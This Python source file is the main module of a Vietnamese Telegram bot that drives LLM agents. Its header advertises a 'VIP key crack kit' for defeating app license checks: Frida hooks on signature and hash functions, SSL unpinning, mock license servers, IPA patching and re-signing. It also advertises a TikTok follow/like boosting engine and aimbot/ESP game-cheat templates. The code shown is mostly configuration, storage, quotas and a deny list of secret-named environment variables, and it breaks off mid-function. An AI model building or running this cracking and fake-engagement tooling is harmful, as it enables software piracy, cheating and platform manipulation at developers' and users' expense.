#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
V89 ULTIMATE CODE FACTORY 2.4  (= 4.1 + 13→18 + VIP KEY CRACK KIT)
=======================================================
Bot Telegram đa năng: nhà máy sinh code + biên dịch + reverse tool + menu động
+ 27 lệnh bản cũ + 27 tool agent + RAG ChromaDB + engine hack game.

BỔ SUNG 2.1 (không xoá gì của 4.1):
   13. Strict JSON/DSML Parser — bóc cả XML <|DSML|>/<invoke>, retry 1 lượt "chỉ JSON thuần"
   14. Context Sliding Window — >100k token thì giữ system + 10 message gần nhất
   15. Self-Modifying Bot — /selfadd sinh handler mới + os.execv restart (admin xác nhận)
   16. Multi-Agent — Planner → Executor → Reviewer (3 system prompt, 1 loop)
   17. Cross-Platform RE — ELF / PE / DEX / APK (Mach-O đã có ở 4.1)
   18. Full Async — subprocess/network/file IO đều asyncio

2.4 · VIP KEY CRACK KIT (rekit_vip.py) — thêm 6 lệnh + 8 tool:
   · /keyvip    full pipeline: phân loại key → hook Frida → patch (auto-heal) → ký lại → mock → báo cáo
   · /keyclass  chẩn đoán loại server key: UDID / JWT / HMAC / license-key / RevenueCat /
                Firebase / Supabase / FairPlay / on-device
   · /hookvip   hook SecKeyVerifySignature · SecKeyRawVerify · CC_SHA256/MD5/SHA1 · CCCrypt ·
                CCHmac · license check ObjC+Swift · keychain · UDID pin · SSL unpin · redirect mock
   · /mockvip   mock license server (replay response thật, mã hoá lại AES-GCM/CBC/XOR, JWT HS256)
   · /resignvip strip chữ ký cũ + entitlements + ký ldid/codesign
   · /decryptvip giải mã blob/capture: AES-GCM/CBC/CTR/ECB · ChaCha20 · RSA · XOR · base64 nhiều lớp
   · /offsetfix  vá 1 chỗ, tự dò lại offset lệch, chỉ vá __text, backup + verify + rollback

Tính năng (18):
  I.  GIAO DIỆN ĐỘNG
   01. Menu Builder — AI tự sinh InlineKeyboard từ câu lệnh tiếng Việt
   02. Progress Realtime — thanh tiến trình + nút Hủy / Thử lại / Log
   03. Dynamic Callback Router — nút do AI tạo ra vẫn bấm được sau khi restart
   04. FSM Wizard — luồng hỏi-đáp nhiều bước cho mọi chức năng
  II. VẠN NĂNG CODE & BIÊN DỊCH
   05. Code Generator đa ngôn ngữ (Python/C++/C#/Lua/Swift/Rust/Go/JS/Java...)
   06. One-Click Compile — g++ / mingw-w64 / dotnet / go / rustc / luac
   07. Auto-Fix Loop — biên dịch lỗi thì AI tự đọc stderr và sửa (tối đa 2 vòng)
   08. Project Scaffolder (Codex) — sinh nguyên dự án nhiều file + zip
   09. Doc Factory — README / API doc / tài liệu kỹ thuật
   10. Snippet Vault — lưu & tái sử dụng code đã sinh
  III. TOOLCHAIN KỸ THUẬT
   11. Binary Inspector — Mach-O / ELF / PE / IPA / APK
   12. Strings & Secret Hunter — bóc URL, API key, Firebase, JWT
   13. Static Patcher — vá byte theo hex, có kiểm tra expect
   14. Disassembler / Assembler — capstone + keystone (nếu cài)
   15. Frida Studio — SSL pinning, JB check, class dump, hook method
   16. Game Menu Templates — ESP/Aimbot overlay C++, Lua Roblox, C# trainer
  IV. HẠ TẦNG
   17. Task Registry — chạy nền, hủy, retry, log, không chặn bot
   18. Multi-LLM Failover + SQLite memory + web healthcheck
"""

from __future__ import annotations

import asyncio
import ast
import base64
import contextlib
import functools
import contextvars
import html
import inspect
import io
import json
import logging
import os
import re
import shutil
import sqlite3
import struct
import subprocess
import sys
import threading
import time
import traceback
import uuid
import zipfile
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Awaitable, Callable, Dict, Iterable, List, Optional, Sequence, Tuple

import httpx
import requests


# ─── 4.5 · TikTok buff engine (tik_boost.py) ───
try:
    import tik_boost  # engine buff follow/like TikTok đa luồng
    HAS_TIKBOOST = True
except Exception:
    tik_boost = None  # type: ignore
    HAS_TIKBOOST = False

from aiogram import BaseMiddleware, Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ChatAction, ParseMode
from aiogram.exceptions import TelegramBadRequest
from aiogram.filters import Command, CommandObject, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import (
    BotCommand,
    BufferedInputFile,
    CallbackQuery,
    FSInputFile,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Message,
)

VERSION = "4.6"  # + [VIP-INTEGRATION] llm/tools/memory/compact/format/routing/downloader/iparev

# ── optional native libs ──────────────────────────────────────────────────────
try:
    import lief  # type: ignore
    HAS_LIEF = True
except Exception:
    lief = None  # type: ignore
    HAS_LIEF = False

try:
    import capstone  # type: ignore
    HAS_CAPSTONE = True
except Exception:
    capstone = None  # type: ignore
    HAS_CAPSTONE = False

# ── [VIP-INTEGRATION] module mới (llm/tools/memory/compact/format/routing/
#    downloader/iparev) — import mềm để bot vẫn chạy nếu thiếu 1 module ──────
try:
    import llm as vip_llm
except Exception as _exc:  # noqa: BLE001
    vip_llm = None  # type: ignore
    log.warning("thiếu llm.py: %s", _exc)
try:
    import tools as vip_tools
except Exception as _exc:  # noqa: BLE001
    vip_tools = None  # type: ignore
    log.warning("thiếu tools.py: %s", _exc)
try:
    import memory as vip_memory
except Exception as _exc:  # noqa: BLE001
    vip_memory = None  # type: ignore
    log.warning("thiếu memory.py: %s", _exc)
try:
    import compact as vip_compact
except Exception as _exc:  # noqa: BLE001
    vip_compact = None  # type: ignore
    log.warning("thiếu compact.py: %s", _exc)
try:
    import format as vip_format
except Exception as _exc:  # noqa: BLE001
    vip_format = None  # type: ignore
    log.warning("thiếu format.py: %s", _exc)
try:
    import routing as vip_routing
except Exception as _exc:  # noqa: BLE001
    vip_routing = None  # type: ignore
    log.warning("thiếu routing.py: %s", _exc)
try:
    import downloader as vip_downloader
except Exception as _exc:  # noqa: BLE001
    vip_downloader = None  # type: ignore
    log.warning("thiếu downloader.py: %s", _exc)
try:
    import iparev as vip_iparev
except Exception as _exc:  # noqa: BLE001
    vip_iparev = None  # type: ignore
    log.warning("thiếu iparev.py: %s", _exc)

# ── [AGENT-MODE] uploads + unified agent loop + RE tools (lief/capstone) ─────
try:
    import uploads as vip_uploads
except Exception as _exc:  # noqa: BLE001
    vip_uploads = None  # type: ignore
try:
    import agent.loop as vip_agent_loop
    import agent.task_registry as vip_task_registry
    import agent.progress as vip_agent_progress
    import agent.crack_flow as vip_crack_flow
except Exception as _exc:  # noqa: BLE001
    vip_agent_loop = None  # type: ignore
    vip_task_registry = None  # type: ignore
    vip_agent_progress = None  # type: ignore
    vip_crack_flow = None  # type: ignore
try:
    import tools_re as vip_tools_re
except Exception as _exc:  # noqa: BLE001
    vip_tools_re = None  # type: ignore
try:
    from env import workspace as vip_env_workspace  # type: ignore
    from env import bash as vip_env_bash  # type: ignore
except Exception:  # noqa: BLE001
    vip_env_workspace = None  # type: ignore
    vip_env_bash = None  # type: ignore

try:
    import keystone  # type: ignore
    HAS_KEYSTONE = True
except Exception:
    keystone = None  # type: ignore
    HAS_KEYSTONE = False

# ── 2.3: RE KIT (crack IPA + server key chống crash) + source patcher ─────────
try:
    import rekit as _rekit  # type: ignore
except Exception:  # pragma: no cover
    _rekit = None  # type: ignore

try:
    import srcpatch as _srcpatch  # type: ignore
except Exception:  # pragma: no cover
    _srcpatch = None  # type: ignore

# ── 2.4: VIP IPA KEY CRACK KIT (phân loại key · bắt/giải mã request · hook sig · ký lại) ──
try:
    import rekit_vip as _vip  # type: ignore
except Exception:  # pragma: no cover
    _vip = None  # type: ignore

# ── 2.7: VIP AUTO (phân tích thật rồi mới hook/patch/ký) + ký IPA không cần macOS ──
try:
    import vip_auto as _vauto  # type: ignore
except Exception:  # pragma: no cover
    _vauto = None  # type: ignore

try:
    import ipasign as _ipasign  # type: ignore
except Exception:  # pragma: no cover
    _ipasign = None  # type: ignore

# ── 2.8: KEYBYPASS (vượt ô nhập key 4 tầng) + DYLIBINJECT (chèn FridaGadget thật) ──
try:
    import keybypass as _keybypass  # type: ignore
except Exception:  # pragma: no cover
    _keybypass = None  # type: ignore

try:
    import dylibinject as _dylibinject  # type: ignore
except Exception:  # pragma: no cover
    _dylibinject = None  # type: ignore

# ── 4.6: OWNGATE (gate license riêng — module rời, không đụng engine cũ) ──
try:
    import owngate_engine as _owngate  # type: ignore
except Exception:  # pragma: no cover
    _owngate = None  # type: ignore

# ── 2.5: SMART ROUTER (bỏ gõ lệnh) + AUTO CRACK (gộp mọi cách crack) + DEEP ANALYZER ──
try:
    import smartrouter as _smart  # type: ignore
except Exception:  # pragma: no cover
    _smart = None  # type: ignore

try:
    import autocrack as _autocrack  # type: ignore
except Exception:  # pragma: no cover
    _autocrack = None  # type: ignore

try:
    import deeppy as _deep  # type: ignore
except Exception:  # pragma: no cover
    _deep = None  # type: ignore

# ── U1: UNIVERSAL ENGINE (runtime-agnostic) ──
# chained fixups + arm64e/PAC · hook mạng 7 tầng · state đa nguồn · bypass detect · ma trận chiến lược
try:
    import universal as _u1  # type: ignore
except Exception:  # pragma: no cover
    _u1 = None  # type: ignore

# ── U2: RUNTIME ENGINES (theo từng runtime) ──
# flutter / unity IL2CPP / swift / hermes / native — bóc string+symbol, sinh hook,
# gợi ý patch chuỗi cùng độ dài. Thuần stdlib, không cần lief/capstone.
try:
    import runtime_u2 as _u2  # type: ignore
except Exception:  # pragma: no cover
    _u2 = None  # type: ignore

# ── IPA MASTER: pipeline crack IPA đầy đủ (FairPlay check → objc scan → vá ARM64 → ký → verify) ──
try:
    import ipa_master as _ipa_master  # type: ignore
except Exception:  # pragma: no cover
    _ipa_master = None  # type: ignore

# ── licensecrack: engine quét license đa chiến lược (S1–S11), chạy mọi runtime ──
try:
    import licensecrack as _lc  # type: ignore
except Exception:  # pragma: no cover
    _lc = None  # type: ignore

# ── 2.2 · P3-1: prompt + persistence lấy thẳng từ module, không transform source ──
# Trước đây start.py regex-thay AGENT_SYSTEM / system chat / UPLOADS / LAST_RESULT
# trong chuỗi bot.py rồi exec → chạy start.py khác hẳn chạy bot.py (và regex chat
# gán `prod_extras.CHAT_SYSTEM` trong khi bot.py không import prod_extras → NameError
# cho MỌI tin nhắn chat thường). Giờ mọi thứ nằm ở đây.
try:
    import prompts as _prompts          # type: ignore
except Exception:                        # pragma: no cover
    _prompts = None                      # type: ignore

try:
    from prod_extras import PersistentDict as _PersistentDict  # type: ignore
except Exception:                                              # pragma: no cover
    _PersistentDict = None                                     # type: ignore


# ═══════════════════════════════════════════════════════════════════════════════
# 0. LOGGING + CONFIG
# ═══════════════════════════════════════════════════════════════════════════════
logging.basicConfig(
    level=os.getenv("LOG_LEVEL", "INFO").upper(),
    format="%(asctime)s | %(levelname)-7s | %(name)s | %(message)s",
)
log = logging.getLogger("v89")


def clean_key(value: Optional[str]) -> str:
    """Chuẩn hoá key dán từ env: bỏ khoảng trắng, nháy, tiền tố Bearer."""
    s = (value or "").strip().strip('"').strip("'")
    if s.lower().startswith("bearer "):
        s = s[7:].strip()
    if s.lower().startswith("token "):
        s = s[6:].strip()
    return s


def env_int(name: str, default: int) -> int:
    try:
        return int(str(os.getenv(name, default)).strip())
    except Exception:
        return default


TELEGRAM_TOKEN = clean_key(os.getenv("TELEGRAM_TOKEN") or os.getenv("BOT_TOKEN"))

GEMINI_KEY = clean_key(os.getenv("GEMINI_API_KEY"))
GROQ_KEY = clean_key(os.getenv("GROQ_API_KEY"))
OPENROUTER_KEY = clean_key(os.getenv("OPENROUTER_KEY"))
NVIDIA_KEY = clean_key(os.getenv("NVIDIA_KEY") or os.getenv("NVIDIA_API_KEY"))
DEEPSEEK_KEY = clean_key(os.getenv("DEEPSEEK_KEY"))
DEEPINFRA_KEY = clean_key(os.getenv("DEEPINFRA_KEY"))
CLOUDFLARE_ACCOUNT_ID = clean_key(os.getenv("CF_ACCOUNT_ID"))
CLOUDFLARE_API_TOKEN = clean_key(os.getenv("CF_API_TOKEN"))
AGNES_KEY = clean_key(os.getenv("AGNES_KEY"))
LLM_API_KEY = clean_key(os.getenv("LLM_API_KEY") or os.getenv("OPENAI_API_KEY"))
GITHUB_TOKEN = clean_key(os.getenv("GITHUB_TOKEN"))

# ── [VIP-INTEGRATION] biến env bổ sung (KHÔNG xoá biến cũ ở trên) ────────────
ALLOWED_TELEGRAM_ID = clean_key(os.getenv("ALLOWED_TELEGRAM_ID"))
FAST_MODEL = clean_key(os.getenv("FAST_MODEL"))
THINK_MODEL = clean_key(os.getenv("THINK_MODEL"))
REASONING_EFFORT = (clean_key(os.getenv("REASONING_EFFORT")) or "medium").lower()
LLM_MODEL = clean_key(os.getenv("LLM_MODEL"))
OPENROUTER_THINK_MODEL = (clean_key(os.getenv("OPENROUTER_THINK_MODEL"))
                          or "anthropic/claude-sonnet-4")
OPENROUTER_FAST_MODEL = (clean_key(os.getenv("OPENROUTER_FAST_MODEL"))
                         or "meta-llama/llama-3.3-70b-instruct")
TELEGRAM_MAX_FILE_MB = env_int("TELEGRAM_MAX_FILE_MB", 20)
LLM_URL = clean_key(os.getenv("LLM_URL")) or "https://api.openai.com/v1"
WORKSPACE_DIR = (os.getenv("WORKSPACE_DIR") or os.getenv("WORKSPACE")
                 or str(Path.cwd() / "workspace"))
os.environ.setdefault("WORKSPACE_DIR", str(WORKSPACE_DIR))

ALLOWED_USERS = {
    int(uid.strip())
    for uid in clean_key(os.getenv("ALLOWED_USERS")).split(",")
    if uid.strip().lstrip("-").isdigit()
}

# ── 2.1 · admin cho Self-Modifying (mục 15) ──────────────────────────────────
# Để trống = chỉ chủ bot đã có trong ALLOWED_USERS được xác nhận restart.
ADMIN_IDS = {
    int(uid.strip())
    for uid in clean_key(os.getenv("ADMIN_IDS")).split(",")
    if uid.strip().lstrip("-").isdigit()
}
if not ADMIN_IDS and ALLOWED_USERS:
    ADMIN_IDS = set(ALLOWED_USERS)

SELFMOD_ENABLED = str(os.getenv("SELFMOD_ENABLED", "1")).strip().lower() not in ("0", "false", "no", "off")
# "multi" = Planner → Executor → Reviewer (mục 16); "single" = loop 1 prompt như 4.1
AGENT_MODE = str(os.getenv("AGENT_MODE", "multi")).strip().lower()
AGENT_REVIEW_ROUNDS = env_int("AGENT_REVIEW_ROUNDS", 2)

FRIDA_GADGET_URL = (
    "https://github.com/frida/frida/releases/download/16.6.5/"
    "frida-gadget-16.6.5-ios-universal.dylib.gz"
)


def _base_workspace() -> Path:
    raw = os.getenv("WORKSPACE") or os.getenv("DATA_DIR") or ""
    path = Path(raw).expanduser() if raw else Path.cwd() / "workspace"
    try:
        path.mkdir(parents=True, exist_ok=True)
    except Exception:
        path = Path.cwd() / "workspace"
        path.mkdir(parents=True, exist_ok=True)
    return path.resolve()


BASE = _base_workspace()
BUILD_DIR = BASE / "builds"
UPLOAD_DIR = BASE / "uploads"
GADGET_PATH = BASE / "FridaGadget.dylib"
DB_PATH = BASE / "v89.sqlite3"
for _p in (BUILD_DIR, UPLOAD_DIR):
    _p.mkdir(parents=True, exist_ok=True)


@dataclass
class Config:
    shell_timeout: int = field(default_factory=lambda: env_int("SHELL_TIMEOUT", 120))
    build_timeout: int = field(default_factory=lambda: env_int("BUILD_TIMEOUT", 240))
    llm_timeout: int = field(default_factory=lambda: env_int("LLM_TIMEOUT", 180))
    max_steps: int = field(default_factory=lambda: env_int("MAX_AGENT_STEPS", 12))
    max_files_per_project: int = field(default_factory=lambda: env_int("MAX_FILES", 30))
    max_file_kb: int = field(default_factory=lambda: env_int("MAX_FILE_KB", 256))
    auto_fix_rounds: int = field(default_factory=lambda: env_int("AUTO_FIX_ROUNDS", 2))
    # ── 2.1 · mục 14: cửa sổ ngữ cảnh ────────────────────────────────────────
    context_token_limit: int = field(default_factory=lambda: env_int("CONTEXT_TOKEN_LIMIT", 100_000))
    context_keep_messages: int = field(default_factory=lambda: env_int("CONTEXT_KEEP_MESSAGES", 10))
    # ── 2.1 · mục 16: ngân sách reviewer ─────────────────────────────────────
    review_rounds: int = field(default_factory=lambda: env_int("AGENT_REVIEW_ROUNDS", 2))
    # ── 2.3 · mục 2: verifier + tự sửa khi tool lỗi + nhớ ngữ cảnh dài ───────
    verify_enabled: bool = field(
        default_factory=lambda: str(os.getenv("AGENT_VERIFIER", "1")).strip().lower()
        not in ("0", "false", "no", "off"))
    verify_min: int = field(default_factory=lambda: env_int("AGENT_VERIFY_MIN", 70))
    verify_rounds: int = field(default_factory=lambda: env_int("AGENT_VERIFY_ROUNDS", 2))
    tool_fail_budget: int = field(default_factory=lambda: env_int("AGENT_TOOL_FAIL_BUDGET", 3))
    memory_digest_chars: int = field(default_factory=lambda: env_int("AGENT_MEMORY_DIGEST", 4000))


CFG = Config()

bot = Bot(
    token=TELEGRAM_TOKEN or "0:placeholder",
    default=DefaultBotProperties(parse_mode=ParseMode.HTML),
)
dp = Dispatcher()


# ═══════════════════════════════════════════════════════════════════════════════
# 1. HELPERS
# ═══════════════════════════════════════════════════════════════════════════════
class V89Error(RuntimeError):
    pass


class TaskCancelled(V89Error):
    pass


def human_bytes(n: float) -> str:
    n = float(n or 0)
    for unit in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024 or unit == "TB":
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024
    return f"{n:.1f}TB"


def truncate(text: str, limit: int, note: str = "…(cắt bớt)") -> str:
    text = text or ""
    if len(text) <= limit:
        return text
    return text[: limit - len(note)] + note


def slugify(text: str, maxlen: int = 28) -> str:
    s = re.sub(r"[^a-zA-Z0-9_\- ]+", "", (text or "project")).strip()
    s = re.sub(r"\s+", "_", s).lower() or "project"
    return s[:maxlen]


def progress_bar(pct: float, width: int = 14) -> str:
    pct = max(0.0, min(100.0, float(pct)))
    filled = int(round(width * pct / 100.0))
    return "▰" * filled + "▱" * (width - filled) + f" {int(pct)}%"


def user_dir(user_id: int) -> Path:
    p = BASE / "users" / str(user_id)
    p.mkdir(parents=True, exist_ok=True)
    return p


def safe_join(root: Path, relative: str) -> Path:
    """Ghép đường dẫn và chặn thoát khỏi root."""
    rel = (relative or "").replace("\\", "/").lstrip("/")
    target = (root / rel).resolve()
    root_r = root.resolve()
    if root_r != target and root_r not in target.parents:
        raise V89Error(f"đường dẫn không hợp lệ: {relative}")
    return target


def save_bytes(path: Path, data: bytes) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)
    return path


def now_iso() -> str:
    return datetime.now(timezone.utc).astimezone().strftime("%Y-%m-%d %H:%M:%S")


def html_escape(text: str) -> str:
    return html.escape(text or "", quote=False)


def code_block(text: str, limit: int = 3500) -> str:
    return f"<pre>{html_escape(truncate(text, limit))}</pre>"




# ═══════════════════════════════════════════════════════════════════════════════
# 1.5 · P0-4 · SAFE PATHS + SANITIZED ENV
# ═══════════════════════════════════════════════════════════════════════════════
def _safe_workspace_path(raw: Any) -> Path:
    """Resolve `raw` về Path tuyệt đối BÊN TRONG BASE. Chặn ../, symlink, absolute escape.

    Mọi chỗ nhận path từ user (cmd_download, t_send_file, tool path arg,
    FSInputFile) PHẢI đi qua đây. Không tin bất kỳ chuỗi nào do user/LLM đưa.
    """
    if raw is None or (isinstance(raw, str) and not raw.strip()):
        raise V89Error("đường dẫn rỗng")
    cand = raw if isinstance(raw, Path) else Path(str(raw).strip())
    if not cand.is_absolute():
        cand = BASE / cand
    try:
        target = cand.resolve(strict=False)
    except Exception as exc:  # noqa: BLE001
        raise V89Error(f"đường dẫn không resolve được: {raw}") from exc
    root_r = BASE.resolve()
    if target != root_r and root_r not in target.parents:
        raise V89Error(f"đường dẫn ra ngoài workspace: {raw}")
    return target


_ENV_BANNED_SUFFIXES = ("_KEY", "_TOKEN", "_SECRET", "_API_KEY", "_API_TOKEN",
                        "_PASSWORD", "_PASS", "_CREDENTIAL", "_CREDENTIALS")
_ENV_BANNED_SUBSTR = ("PASSWORD", "SECRET", "APIKEY", "API_KEY", "TOKEN")


def _sanitized_env() -> Dict[str, str]:
    """Bản sao os.environ đã lọc secret — dùng cho ash() (shell do LLM viết).

    Không lọc gì khác ngoài secret: PATH, HOME, LANG, TERM, USER, TMPDIR vẫn còn.
    Nếu LLM viết `env` thì không thấy *_KEY/*_TOKEN/*_PASSWORD nữa.
    """
    env: Dict[str, str] = {}
    for k, v in os.environ.items():
        ku = k.upper()
        if any(ku.endswith(sfx) for sfx in _ENV_BANNED_SUFFIXES):
            continue
        if any(sub in ku for sub in _ENV_BANNED_SUBSTR):
            continue
        env[k] = v
    env.setdefault("LANG", "C.UTF-8")
    return env

# ═══════════════════════════════════════════════════════════════════════════════
# 2. STORAGE (SQLite: history / snippets / menus / builds)
# ═══════════════════════════════════════════════════════════════════════════════
_DB_LOCK = threading.Lock()


def db() -> sqlite3.Connection:
    conn = sqlite3.connect(str(DB_PATH), timeout=20, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn


def init_db() -> None:
    with _DB_LOCK, db() as conn:
        conn.executescript(
            """
            CREATE TABLE IF NOT EXISTS history (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NOT NULL,
                role TEXT NOT NULL,
                content TEXT NOT NULL,
                created_at TEXT NOT NULL
            );
            CREATE TABLE IF NOT EXISTS snippets (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NOT NULL,
                name TEXT NOT NULL,
                language TEXT NOT NULL,
                code TEXT NOT NULL,
                created_at TEXT NOT NULL
            );
            CREATE TABLE IF NOT EXISTS menus (
                menu_id TEXT PRIMARY KEY,
                user_id INTEGER NOT NULL,
                title TEXT NOT NULL,
                payload TEXT NOT NULL,
                created_at TEXT NOT NULL
            );
            CREATE TABLE IF NOT EXISTS builds (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NOT NULL,
                name TEXT NOT NULL,
                language TEXT NOT NULL,
                target TEXT NOT NULL,
                status TEXT NOT NULL,
                artifact TEXT,
                log TEXT,
                created_at TEXT NOT NULL
            );
            CREATE TABLE IF NOT EXISTS usage (
                user_id INTEGER NOT NULL,
                day TEXT NOT NULL,
                kind TEXT NOT NULL,
                n INTEGER NOT NULL DEFAULT 0,
                updated_at TEXT NOT NULL,
                PRIMARY KEY (user_id, day, kind)
            );
            CREATE INDEX IF NOT EXISTS idx_history_user ON history(user_id, id DESC);
            """
        )
        conn.commit()


def db_exec(sql: str, args: Sequence[Any] = ()) -> None:
    with _DB_LOCK, db() as conn:
        conn.execute(sql, args)
        conn.commit()


def db_all(sql: str, args: Sequence[Any] = ()) -> List[sqlite3.Row]:
    with _DB_LOCK, db() as conn:
        return list(conn.execute(sql, args).fetchall())


def save_history(user_id: int, role: str, content: str) -> None:
    db_exec(
        "INSERT INTO history (user_id, role, content, created_at) VALUES (?,?,?,?)",
        (user_id, role, content[:20000], now_iso()),
    )


def load_history(user_id: int, limit: int = 14) -> List[Dict[str, str]]:
    rows = db_all(
        "SELECT role, content FROM history WHERE user_id=? ORDER BY id DESC LIMIT ?",
        (user_id, limit),
    )
    return [{"role": r["role"], "content": r["content"]} for r in reversed(rows)]


def clear_history(user_id: int) -> None:
    db_exec("DELETE FROM history WHERE user_id=?", (user_id,))


def add_snippet(user_id: int, name: str, language: str, code: str) -> None:
    db_exec(
        "INSERT INTO snippets (user_id, name, language, code, created_at) VALUES (?,?,?,?,?)",
        (user_id, name[:80], language[:32], code[:200000], now_iso()),
    )


def list_snippets(user_id: int, limit: int = 20) -> List[sqlite3.Row]:
    return db_all(
        "SELECT id, name, language, length(code) AS size, created_at "
        "FROM snippets WHERE user_id=? ORDER BY id DESC LIMIT ?",
        (user_id, limit),
    )


def get_snippet(user_id: int, snippet_id: int) -> Optional[sqlite3.Row]:
    rows = db_all(
        "SELECT * FROM snippets WHERE user_id=? AND id=?", (user_id, snippet_id)
    )
    return rows[0] if rows else None


def save_menu(menu_id: str, user_id: int, title: str, payload: Dict[str, Any]) -> None:
    db_exec(
        "INSERT OR REPLACE INTO menus (menu_id, user_id, title, payload, created_at) "
        "VALUES (?,?,?,?,?)",
        (menu_id, user_id, title[:120], json.dumps(payload, ensure_ascii=False), now_iso()),
    )


def load_menu(menu_id: str) -> Optional[sqlite3.Row]:
    rows = db_all("SELECT * FROM menus WHERE menu_id=?", (menu_id,))
    return rows[0] if rows else None


def record_build(
    user_id: int, name: str, language: str, target: str, status: str,
    artifact: str = "", build_log: str = "",
) -> None:
    db_exec(
        "INSERT INTO builds (user_id, name, language, target, status, artifact, log, created_at) "
        "VALUES (?,?,?,?,?,?,?,?)",
        (user_id, name[:80], language[:24], target[:16], status, artifact[:300],
         build_log[-4000:], now_iso()),
    )


init_db()


# ═══════════════════════════════════════════════════════════════════════════════
# 2.6 · 2.2 P3-3 — QUOTA THEO USER + CỔNG HỦY THẬT
#   (a) mỗi user có hạn mức lượt task/ngày (mặc định 30, 0 = không giới hạn)
#   (b) mỗi user chỉ chạy N task nặng song song (mặc định 1)
#   (c) cancel dùng contextvar → hủy được cả lúc đang CHỜ LLM / chờ subprocess,
#       không phải đợi tới bước LLM kế tiếp như bản 4.1
# ═══════════════════════════════════════════════════════════════════════════════
QUOTA_ENABLED = str(os.getenv("QUOTA_ENABLED", "1")).strip().lower() not in (
    "0", "false", "no", "off"
)
DAILY_QUOTA = env_int("DAILY_QUOTA_PER_USER", 30)        # 0 = không giới hạn
MAX_HEAVY_PER_USER = env_int("MAX_HEAVY_PER_USER", 1)    # 0 = không giới hạn

# task có gọi LLM → tính quota
QUOTA_KINDS = {"agent", "code", "project", "doc", "menu", "legacy", "build_upload", "frida_inject"}
# task nặng (chiếm CPU/RAM/LLM lâu) → giới hạn song song mỗi user
HEAVY_KINDS = {"agent", "code", "project", "legacy", "build_upload", "frida_inject"}


def _today() -> str:
    return datetime.now().strftime("%Y-%m-%d")


def quota_used(user_id: int, day: Optional[str] = None) -> int:
    day = day or _today()
    rows = db_all("SELECT COALESCE(SUM(n),0) AS n FROM usage WHERE user_id=? AND day=?",
                  (int(user_id), day))
    return int(rows[0]["n"]) if rows else 0


def quota_add(user_id: int, kind: str, n: int = 1) -> None:
    db_exec(
        "INSERT INTO usage (user_id, day, kind, n, updated_at) VALUES (?,?,?,?,?) "
        "ON CONFLICT(user_id, day, kind) DO UPDATE SET n = n + excluded.n, "
        "updated_at = excluded.updated_at",
        (int(user_id), _today(), kind[:32], int(n), now_iso()),
    )


def quota_breakdown(user_id: int, day: Optional[str] = None) -> List[Tuple[str, int]]:
    day = day or _today()
    rows = db_all(
        "SELECT kind, SUM(n) AS n FROM usage WHERE user_id=? AND day=? GROUP BY kind "
        "ORDER BY n DESC", (int(user_id), day))
    return [(str(r["kind"]), int(r["n"])) for r in rows]


def quota_left(user_id: int) -> int:
    """Số lượt còn lại hôm nay; -1 = không giới hạn."""
    if not QUOTA_ENABLED or DAILY_QUOTA <= 0:
        return -1
    return max(0, DAILY_QUOTA - quota_used(user_id))


def heavy_running(user_id: int) -> int:
    return sum(
        1 for t in TASKS.values()
        if t.user_id == int(user_id) and t.status == "running" and t.kind in HEAVY_KINDS
    )


def quota_block_reason(user_id: int, kind: str) -> str:
    """Chuỗi rỗng = được chạy. Khác rỗng = lý do chặn (tiếng Việt, gửi thẳng cho user)."""
    if kind in HEAVY_KINDS and MAX_HEAVY_PER_USER > 0:
        running = heavy_running(user_id)
        if running >= MAX_HEAVY_PER_USER:
            return (f"⏳ Bạn đang có {running} task nặng chạy song song "
                    f"(giới hạn {MAX_HEAVY_PER_USER}). "
                    f"Đợi nó xong, hoặc bấm ✖️ Hủy trên card tiến trình rồi chạy lại.")
    if kind in QUOTA_KINDS and QUOTA_ENABLED and DAILY_QUOTA > 0:
        used = quota_used(user_id)
        if used >= DAILY_QUOTA:
            return (f"🚦 Hết hạn mức hôm nay: {used}/{DAILY_QUOTA} lượt. "
                    f"Giới hạn tự reset 0h (giờ máy).\n"
                    f"Xem chi tiết: /quota · đổi hạn mức: biến DAILY_QUOTA_PER_USER trong .env")
    return ""


# ── Cổng hủy: card.check_cancel() chỉ chạy giữa các bước → chờ LLM là kẹt ────
_CANCEL_CTX: contextvars.ContextVar[Optional[asyncio.Event]] = contextvars.ContextVar(
    "v89_cancel", default=None
)


def active_cancel() -> Optional[asyncio.Event]:
    return _CANCEL_CTX.get()


async def await_cancellable(
    coro: Awaitable[Any],
    on_cancel: Optional[Callable[[], None]] = None,
    poll: float = 0.35,
) -> Any:
    """Await một coroutine nhưng phản ứng với nút Hủy trong ~0.35s.

    Dùng cho: gọi LLM (httpx), chờ subprocess, chờ thread. Hủy xong raise
    TaskCancelled → _run_task bắt và đánh dấu task "🛑 Đã hủy".
    """
    event = active_cancel()
    task = asyncio.ensure_future(coro)
    if event is None:
        return await task
    try:
        while True:
            if task.done():
                return task.result()
            done, _ = await asyncio.wait({task}, timeout=poll)
            if done:
                return task.result()
            if event.is_set():
                if on_cancel is not None:
                    with contextlib.suppress(Exception):
                        on_cancel()
                task.cancel()
                with contextlib.suppress(BaseException):
                    await task
                raise TaskCancelled("người dùng đã hủy")
    except asyncio.CancelledError:
        task.cancel()
        raise


# ═══════════════════════════════════════════════════════════════════════════════
# 3. LLM — multi-provider failover
# ═══════════════════════════════════════════════════════════════════════════════
@dataclass
class Provider:
    name: str
    url: str
    key: str
    model: str


def get_providers() -> List[Provider]:
    out: List[Provider] = []

    if NVIDIA_KEY:
        out.append(Provider(
            "NVIDIA-Kimi",
            clean_key(os.getenv("NVIDIA_BASE_URL")) or "https://integrate.api.nvidia.com/v1" + "/chat/completions",
            NVIDIA_KEY,
            clean_key(os.getenv("NVIDIA_MODEL")) or "moonshotai/kimi-k3.1-pro",
        ))
    if CLOUDFLARE_ACCOUNT_ID and CLOUDFLARE_API_TOKEN:
        out.append(Provider(
            "Cloudflare-Qwen",
